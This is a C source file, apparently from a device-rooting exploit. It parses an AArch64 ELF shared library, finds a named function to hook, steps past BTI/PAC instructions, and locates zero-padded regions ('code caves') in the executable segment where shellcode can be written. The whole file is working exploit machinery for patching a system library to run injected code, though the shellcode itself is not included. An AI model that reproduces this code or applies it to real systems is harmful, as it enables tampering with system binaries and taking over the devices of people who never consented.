#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdint.h>
#include <sys/stat.h>
#include <linux/elf.h>
#include "reporter.h"

static int range_end(uint64_t start, uint64_t length, uint64_t *end) {
    if (start > UINT64_MAX - length) return -1;
    *end = start + length;
    return 0;
}

static int ranges_overlap(uint64_t a0, uint64_t a1, uint64_t b0, uint64_t b1) {
    return a0 < b1 && b0 < a1;
}

static int pread_exact(int fd, void *buffer, size_t length, uint64_t offset) {
    size_t done = 0;
    if (length > (size_t)INT64_MAX ||
            offset > (uint64_t)INT64_MAX - (uint64_t)length) return -1;
    while (done < length) {
        ssize_t n = pread(fd, (char *)buffer + done, length - done,
                          (off_t)(offset + done));
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

/* Return 1 only for an all-zero range already present in the file. */
static int zero_file_range(int fd, uint64_t offset, size_t length) {
    unsigned char buffer[256];
    size_t done = 0;
    while (done < length) {
        size_t chunk = length - done;
        if (chunk > sizeof(buffer)) chunk = sizeof(buffer);
        if (pread_exact(fd, buffer, chunk, offset + done)) return -1;
        for (size_t i = 0; i < chunk; i++) {
            if (buffer[i] != 0) return 0;
        }
        done += chunk;
    }
    return 1;
}

/* Tail-page slack is usable only when it is real zero padding, not another
 * segment, section or ELF metadata. In particular, p_offset + p_filesz can be
 * exactly the next RW PT_LOAD (HZH4: .data.rel.ro at 0x0f6d80). */
static int tail_range_is_free(int fd, const Elf64_Ehdr *hdr, int executable_index,
                              uint64_t offset, size_t length,
                              struct Reporter *reporter) {
    uint64_t end;
    struct stat st;
    if (range_end(offset, length, &end) || fstat(fd, &st) || st.st_size < 0 ||
            end > (uint64_t)st.st_size) {
        REPORTLN("payload tail 0x%llx + 0x%zx is outside the existing file",
                 (unsigned long long)offset, length);
        return 0;
    }

    for (int i = 0; i < hdr->e_phnum; i++) {
        Elf64_Phdr phdr;
        if (pread_exact(fd, &phdr, sizeof(phdr),
                        hdr->e_phoff + (uint64_t)i * sizeof(phdr))) return 0;
        if (i == executable_index || phdr.p_type != PT_LOAD || !phdr.p_filesz)
            continue;
        uint64_t other_end;
        if (range_end(phdr.p_offset, phdr.p_filesz, &other_end)) return 0;
        if (ranges_overlap(offset, end, phdr.p_offset, other_end)) {
            REPORTLN("payload tail 0x%llx-0x%llx collides with PT_LOAD[%d] at 0x%llx",
                     (unsigned long long)offset, (unsigned long long)end, i,
                     (unsigned long long)phdr.p_offset);
            return 0;
        }
    }

    for (int i = 0; i < hdr->e_shnum; i++) {
        Elf64_Shdr shdr;
        if (pread_exact(fd, &shdr, sizeof(shdr),
                        hdr->e_shoff + (uint64_t)i * sizeof(shdr))) return 0;
        if (shdr.sh_type == SHT_NOBITS || !shdr.sh_size) continue;
        uint64_t other_end;
        if (range_end(shdr.sh_offset, shdr.sh_size, &other_end)) return 0;
        if (ranges_overlap(offset, end, shdr.sh_offset, other_end)) {
            REPORTLN("payload tail 0x%llx-0x%llx collides with section[%d] at 0x%llx",
                     (unsigned long long)offset, (unsigned long long)end, i,
                     (unsigned long long)shdr.sh_offset);
            return 0;
        }
    }

    const uint64_t tables[2] = { hdr->e_phoff, hdr->e_shoff };
    const uint64_t lengths[2] = {
        (uint64_t)hdr->e_phnum * sizeof(Elf64_Phdr),
        (uint64_t)hdr->e_shnum * sizeof(Elf64_Shdr)
    };
    for (int i = 0; i < 2; i++) {
        uint64_t other_end;
        if (range_end(tables[i], lengths[i], &other_end)) return 0;
        if (ranges_overlap(offset, end, tables[i], other_end)) {
            REPORTLN("payload tail collides with ELF metadata");
            return 0;
        }
    }

    int zero = zero_file_range(fd, offset, length);
    if (zero != 1) {
        REPORTLN("payload tail 0x%llx is not readable zero padding",
                 (unsigned long long)offset);
        return 0;
    }
    return 1;
}

/* Prefer genuine zero tail-page slack. Otherwise use a 16-byte-aligned zero
 * run inside the executable PT_LOAD, as in current DFRoot, but never mistake
 * another PT_LOAD for slack. The caller passes the padded stage size. */
static int find_payload_area(int fd, const Elf64_Ehdr *hdr, int executable_index,
                             uint64_t exec_off, uint64_t exec_filesz,
                             size_t shellcode_size, uint64_t *out_off,
                             struct Reporter *reporter) {
    uint64_t tail_off;
    if (!shellcode_size || (shellcode_size & 15) ||
            range_end(exec_off, exec_filesz, &tail_off)) {
        REPORTLN("invalid padded shellcode size or executable range");
        return 1;
    }

    long page = sysconf(_SC_PAGESIZE);
    if (page <= 0) {
        REPORTLN("cannot determine runtime page size");
        return 1;
    }
    uint64_t page_off = tail_off % (uint64_t)page;
    uint64_t slack = page_off ? (uint64_t)page - page_off : 0;
    if ((tail_off & 15) == 0 && shellcode_size <= slack &&
            tail_range_is_free(fd, hdr, executable_index, tail_off,
                               shellcode_size, reporter)) {
        *out_off = tail_off;
        REPORTLN("using verified zero tail padding at 0x%llx (%zu bytes)",
                 (unsigned long long)tail_off, shellcode_size);
        return 0;
    }
    if (shellcode_size > slack) {
        REPORTLN("shellcode (%zu bytes) exceeds tail-page slack (%llu bytes)",
                 shellcode_size, (unsigned long long)slack);
    } else {
        REPORTLN("tail padding at 0x%llx failed collision/alignment/zero checks",
                 (unsigned long long)tail_off);
    }

    unsigned char buffer[4096];
    uint64_t run_start = 0, run_len = 0, max_start = 0, max_len = 0;
    for (uint64_t done = 0; done < exec_filesz;) {
        size_t chunk = exec_filesz - done > sizeof(buffer)
                     ? sizeof(buffer) : (size_t)(exec_filesz - done);
        if (pread_exact(fd, buffer, chunk, exec_off + done)) {
            REPORTLN("failed while scanning executable padding");
            return 1;
        }
        for (size_t i = 0; i < chunk; i++) {
            if (buffer[i] != 0) {
                run_len = 0;
                continue;
            }
            if (!run_len) run_start = exec_off + done + (uint64_t)i;
            run_len++;
            if (run_len > max_len) {
                max_len = run_len;
                max_start = run_start;
            }
            uint64_t run_end = run_start + run_len;
            uint64_t aligned = (run_start + 15) & ~(uint64_t)15;
            if (aligned >= run_start && run_end >= aligned &&
                    run_end - aligned >= shellcode_size) {
                *out_off = aligned;
                REPORTLN("using aligned executable zero cave at 0x%llx (%zu bytes)",
                         (unsigned long long)aligned, shellcode_size);
                return 0;
            }
        }
        done += chunk;
    }

    REPORTLN("no safe payload area: stage=%zu bytes, largest zero run=%llu at 0x%llx",
             shellcode_size, (unsigned long long)max_len,
             (unsigned long long)max_start);
    return 1;
}

int find_hook_target(const char *libcxx, const char *symname,
                     uint64_t *hook_target, uint64_t *payload_target,
                     uint32_t *first_instruction, size_t shellcode_size,
                     struct Reporter *reporter) {
    *hook_target = 0;
    *payload_target = 0;

    int fd = open(libcxx, O_RDONLY);
    if (fd < 0) {
        REPORTLN("open %s failed: %s", libcxx, strerror(errno));
        return 1;
    }

    Elf64_Ehdr hdr;
    if (pread_exact(fd, &hdr, sizeof(hdr), 0)) {
        REPORTLN("read ELF header from %s failed: %s", libcxx, strerror(errno));
        close(fd); return 1;
    }
    if (memcmp(hdr.e_ident, "\x7f" "ELF", 4) != 0 ||
            hdr.e_ident[EI_CLASS] != ELFCLASS64 ||
            hdr.e_ident[EI_DATA] != ELFDATA2LSB || hdr.e_machine != EM_AARCH64) {
        REPORTLN("invalid or non-AArch64 ELF64: %s", libcxx);
        close(fd); return 1;
    }
    if (hdr.e_phentsize != sizeof(Elf64_Phdr) ||
            hdr.e_shentsize != sizeof(Elf64_Shdr)) {
        REPORTLN("invalid ELF header entry sizes in %s", libcxx);
        close(fd); return 1;
    }

    int executable_index = -1;
    uint64_t executable_off = 0, executable_filesz = 0;
    uint64_t executable_vaddr = 0, tail_off = 0;
    for (int i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr phdr;
        if (pread_exact(fd, &phdr, sizeof(phdr),
                        hdr.e_phoff + (uint64_t)i * sizeof(phdr))) {
            REPORTLN("read phdr[%d] failed: %s", i, strerror(errno));
            close(fd); return 1;
        }
        if (phdr.p_type == PT_LOAD && (phdr.p_flags & PF_X)) {
            executable_index  = i;
            executable_off    = phdr.p_offset;
            executable_filesz = phdr.p_filesz;
            executable_vaddr  = phdr.p_vaddr;
            tail_off          = phdr.p_offset + phdr.p_filesz;
            break;
        }
    }
    if (executable_index < 0 || executable_filesz < 4 ||
            range_end(executable_off, executable_filesz, &tail_off)) {
        REPORTLN("no valid executable PT_LOAD segment found in %s", libcxx);
        close(fd); return 1;
    }

    Elf64_Shdr str_shdr;
    if (pread_exact(fd, &str_shdr, sizeof(str_shdr),
                    hdr.e_shoff + (uint64_t)hdr.e_shstrndx * sizeof(str_shdr))) {
        REPORTLN("lseek64 shstrndx failed: %s", strerror(errno));
        close(fd); return 1;
    }

    uint64_t dynstr = 0, dynsym_offset = 0, dynsym_size = 0;
    for (int i = 0; i < hdr.e_shnum; i++) {
        Elf64_Shdr shdr;
        if (pread_exact(fd, &shdr, sizeof(shdr),
                        hdr.e_shoff + (uint64_t)i * sizeof(shdr))) {
            REPORTLN("lseek64 shdr[%d] failed: %s", i, strerror(errno));
            close(fd); return 1;
        }
        char name[100] = {0};
        if (shdr.sh_name >= str_shdr.sh_size ||
                pread_exact(fd, name, sizeof(name) - 1,
                            str_shdr.sh_offset + shdr.sh_name)) {
            REPORTLN("read sh_name[%d] failed: %s", i, strerror(errno));
            close(fd); return 1;
        }
        if (strcmp(name, ".dynstr") == 0) dynstr = shdr.sh_offset;
        if (strcmp(name, ".dynsym") == 0) {
            dynsym_offset = shdr.sh_offset;
            dynsym_size = shdr.sh_size;
        }
    }

    if (dynstr == 0 || dynsym_offset == 0) {
        REPORTLN(".dynstr or .dynsym not found in %s", libcxx);
        close(fd); return 1;
    }

    for (uint64_t i = 0; i < dynsym_size / sizeof(Elf64_Sym); i++) {
        Elf64_Sym sym;
        if (pread_exact(fd, &sym, sizeof(sym),
                        dynsym_offset + i * sizeof(sym))) {
            REPORTLN("read dynsym[%llu] failed: %s", (unsigned long long)i,
                     strerror(errno));
            close(fd); return 1;
        }
        char name[200] = {0};
        if (pread_exact(fd, name, sizeof(name) - 1, dynstr + sym.st_name)) {
            REPORTLN("read st_name[%llu] failed: %s", (unsigned long long)i,
                     strerror(errno));
            close(fd); return 1;
        }
        if (strcmp(name, symname) == 0) {
            if (sym.st_value < executable_vaddr) continue;
            uint64_t offset = sym.st_value - executable_vaddr + executable_off;
            uint64_t executable_end;
            if (range_end(executable_off, executable_filesz, &executable_end) ||
                    offset < executable_off || offset > executable_end - 4) {
                REPORTLN("symbol %s is outside the executable PT_LOAD", symname);
                close(fd); return 1;
            }
            *hook_target = offset;
            break;
        }
    }

    if (*hook_target == 0) {
        REPORTLN("symbol %s not found in %s", symname, libcxx);
        close(fd); return 1;
    }

    if (pread_exact(fd, first_instruction, sizeof(*first_instruction), *hook_target)) {
        REPORTLN("read first instruction failed: %s", strerror(errno));
        close(fd); return 1;
    }

    for (int adv = 0; adv < 2; adv++) {
        switch (*first_instruction) {
        case 0xd503233fU: /* PACIASP */
        case 0xd503237fU: /* PACIBSP */
        case 0xd503241fU: /* BTI */
        case 0xd503245fU: /* BTI c */
        case 0xd503249fU: /* BTI j */
        case 0xd50324dfU: /* BTI jc */
            *hook_target += 4UL;
            if (pread_exact(fd, first_instruction, sizeof(*first_instruction),
                            *hook_target)) {
                REPORTLN("read BTI/PAC preamble failed: %s", strerror(errno));
                close(fd); return 1;
            }
            continue;
        default:
            break;
        }
        break;
    }

    if (find_payload_area(fd, &hdr, executable_index,
                          executable_off, executable_filesz, shellcode_size,
                          payload_target, reporter)) {
        close(fd); return 1;
    }

    close(fd);
    return 0;
}
